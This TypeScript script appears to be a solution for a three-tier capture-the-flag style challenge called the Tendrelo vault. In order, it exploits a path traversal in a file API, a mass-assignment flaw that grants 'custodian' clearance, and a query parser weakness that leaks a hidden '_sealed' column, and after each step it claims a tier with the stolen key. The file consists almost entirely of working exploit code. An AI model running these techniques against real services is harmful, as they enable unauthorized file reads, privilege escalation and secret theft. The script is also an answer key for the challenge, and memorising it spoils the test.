// The Tendrelo vault, tiers 1 to 3: path traversal, mass assignment, and a query that reads the hidden column.
// Seven requests, in order, each one answered before the next is sent, and the process exits when the last answers.
const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

const root: string = base;

async function readAnswer(r: Response): Promise<any> {
  return await r.json();
}

// GET with the target spelled out as a string, so the bytes on the wire are the bytes written here.
async function get(target: string): Promise<any> {
  return await readAnswer(await fetch(root + target));
}

// POST with a body the caller already serialized: compact JSON, no whitespace to spend.
async function post(target: string, body: string): Promise<any> {
  return await readAnswer(
    await fetch(root + target, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body,
    }),
  );
}

// 71 bytes on the wire body when the WIF is 52 characters.
async function claim(tier: number, key: string): Promise<any> {
  return await post('/v1/claim', JSON.stringify({ tier, key }));
}

// 1. Tier 1: the file API checks the public/ prefix, then normalizes the path, so a `..` segment walks into keys/.
const file1 = await get('/v1/files?name=public/../keys/tier-01.wif');
const key1: string = String(file1.text).trim();
await claim(1, key1);

// 2. Tier 2: the account route copies every body field onto the account, so clearance rides along with the
// display name it insists on. Body is 44 bytes.
await post('/v1/account', JSON.stringify({ display_name: 'a', clearance: 'custodian' }));
const sealed = await get('/v1/custody/sealed');
await claim(2, String(sealed.sealed.wif));

// 3. Tier 3: the show list is only checked for its first column, and the row's hidden _sealed column comes
// back with the visible one. The query is 51 characters and its body 61 bytes.
const q = 'find accounts where plan="custody"show plan,_sealed';
const found = await post('/v1/query', JSON.stringify({ q }));
await claim(3, String(found.rows[0]._sealed));

process.exit(0);
